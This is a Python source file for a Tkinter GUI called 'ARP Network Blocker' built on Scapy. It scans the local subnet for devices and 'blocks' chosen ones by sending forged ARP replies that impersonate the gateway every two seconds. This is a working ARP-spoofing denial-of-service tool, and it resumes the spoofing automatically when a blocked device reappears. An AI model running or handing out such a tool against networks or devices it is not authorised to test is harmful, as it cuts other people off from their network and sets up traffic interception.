import tkinter as tk
from tkinter import messagebox, simpledialog, ttk
from scapy.all import ARP, Ether, srp, sendp, conf, get_if_addr, get_if_hwaddr
import threading
import time
import ipaddress
import subprocess
import os
import sys
import json

BLOCKED_DEVICES_FILE = "blocked_devices.json"

# Ensure running as root
if os.geteuid() != 0:
    print("[!] Please run as root (sudo).")
    sys.exit(1)

conf.verb = 0  # Silence Scapy output

class ARPBlockerApp(tk.Tk):
    def __init__(self):
        super().__init__()
        self.title("ARP Network Blocker")
        self.geometry("800x600")
        self.configure(bg="#2e3440")
        self.protocol("WM_DELETE_WINDOW", self.on_close)

        self.interface = self.select_interface()
        if not self.interface:
            messagebox.showerror("Error", "No active network interface found.")
            self.destroy()
            return

        self.gateway_ip = self.get_gateway_ip()
        if not self.gateway_ip:
            messagebox.showerror("Error", "Cannot detect gateway IP.")
            self.destroy()
            return

        self.subnet = self.get_subnet()
        if not self.subnet:
            answer = simpledialog.askstring("Input subnet", "Enter subnet in CIDR (e.g. 192.168.1.0/24):")
            try:
                ipaddress.ip_network(answer, strict=False)
                self.subnet = answer
            except Exception:
                messagebox.showerror("Error", "Invalid subnet format.")
                self.destroy()
                return

        self.blocked_macs = self.load_blocked_devices()
        self.devices = []
        self.arp_threads = {}
        self.create_widgets()

    def create_widgets(self):
        style = ttk.Style()
        style.theme_use("clam")
        style.configure("TButton", padding=6, relief="flat", background="#4c566a", foreground="white")
        style.configure("TLabel", background="#2e3440", foreground="white")
        style.configure("TFrame", background="#2e3440")

        top = ttk.Frame(self)
        top.pack(pady=10, fill=tk.X)

        ttk.Label(top, text=f"Interface: {self.interface}").pack(side=tk.LEFT, padx=10)
        ttk.Label(top, text=f"Gateway IP: {self.gateway_ip}").pack(side=tk.RIGHT, padx=10)

        self.scan_btn = ttk.Button(self, text="🔍 Scan Network", command=self.scan_network)
        self.scan_btn.pack(pady=10)

        self.device_list = tk.Listbox(self, height=20, font=("Consolas", 12), bg="#3b4252", fg="white",
                                      selectbackground="#88c0d0", selectforeground="black")
        self.device_list.pack(fill=tk.BOTH, expand=True, padx=20, pady=10)

        btns = ttk.Frame(self)
        btns.pack(pady=10)
        ttk.Button(btns, text="🚫 Block Selected", command=self.block_selected).pack(side=tk.LEFT, padx=10)
        ttk.Button(btns, text="✅ Unblock Selected", command=self.unblock_selected).pack(side=tk.LEFT, padx=10)

        self.status = tk.Label(self, text="Ready", anchor="w", bg="#2e3440", fg="#d8dee9")
        self.status.pack(fill=tk.X, padx=10, pady=5)

    def log_status(self, msg):
        self.status.config(text=msg)
        self.update_idletasks()

    def select_interface(self):
        try:
            result = subprocess.check_output("ip -o link show | awk -F': ' '{print $2}'", shell=True).decode()
            interfaces = [i for i in result.splitlines() if not i.startswith("lo")]
            for iface in interfaces:
                try:
                    ip = get_if_addr(iface)
                    if ip and not ip.startswith("127."):
                        return iface
                except Exception:
                    continue
        except Exception:
            pass
        return None

    def get_gateway_ip(self):
        try:
            route = subprocess.check_output("ip route | grep default", shell=True).decode()
            return route.split()[2]
        except Exception:
            return None

    def get_subnet(self):
        try:
            ip_info = subprocess.check_output(f"ip -4 addr show {self.interface}", shell=True).decode()
            for line in ip_info.splitlines():
                line = line.strip()
                if line.startswith("inet"):
                    return line.split()[1]
        except Exception:
            return None

    def scan_network(self):
        self.device_list.delete(0, tk.END)
        self.devices = []
        self.log_status("Scanning network...")

        def _scan():
            try:
                arp = ARP(pdst=self.subnet)
                ether = Ether(dst="ff:ff:ff:ff:ff:ff")
                packet = ether / arp
                answered = srp(packet, timeout=3, iface=self.interface, verbose=0)[0]

                self.devices = [(rcv.psrc, rcv.hwsrc) for _, rcv in answered]
                self.update_listbox()

                # Restart ARP spoofing for previously blocked devices if found again
                for ip, mac in self.devices:
                    if mac in self.blocked_macs and mac not in self.arp_threads:
                        t = threading.Thread(target=self.arp_spoof, args=(ip, mac), daemon=True)
                        t.start()
                        self.arp_threads[mac] = t

                self.log_status(f"Found {len(self.devices)} device(s).")
            except Exception as e:
                self.log_status(f"Error: {e}")

        threading.Thread(target=_scan, daemon=True).start()

    def arp_spoof(self, ip, mac):
        while mac in self.blocked_macs:
            ether = Ether(dst=mac)
            arp = ARP(op=2, pdst=ip, hwdst=mac, psrc=self.gateway_ip)
            pkt = ether / arp
            sendp(pkt, iface=self.interface, verbose=0)
            time.sleep(2)

    def block_selected(self):
        sel = self.device_list.curselection()
        if not sel:
            messagebox.showinfo("Info", "Select a device.")
            return

        idx = sel[0]
        ip, mac = self.devices[idx]
        if mac in self.blocked_macs:
            return

        self.blocked_macs.add(mac)
        self.save_blocked_devices()
        t = threading.Thread(target=self.arp_spoof, args=(ip, mac), daemon=True)
        t.start()
        self.arp_threads[mac] = t
        self.update_listbox()
        self.log_status(f"Blocking {ip} ({mac})")

    def unblock_selected(self):
        sel = self.device_list.curselection()
        if not sel:
            return

        idx = sel[0]
        _, mac = self.devices[idx]
        self.blocked_macs.discard(mac)
        self.save_blocked_devices()
        self.update_listbox()
        self.log_status(f"Unblocked {mac}")

    def update_listbox(self):
        self.device_list.delete(0, tk.END)
        for ip, mac in self.devices:
            tag = " [BLOCKED]" if mac in self.blocked_macs else ""
            self.device_list.insert(tk.END, f"{ip:15}  {mac}{tag}")

    def load_blocked_devices(self):
        try:
            with open(BLOCKED_DEVICES_FILE, "r") as f:
                return set(json.load(f))
        except:
            return set()

    def save_blocked_devices(self):
        try:
            with open(BLOCKED_DEVICES_FILE, "w") as f:
                json.dump(list(self.blocked_macs), f)
        except:
            pass

    def on_close(self):
        if messagebox.askokcancel("Quit", "Exit the app?"):
            self.save_blocked_devices()
            self.destroy()

if __name__ == "__main__":
    app = ARPBlockerApp()
    app.mainloop()
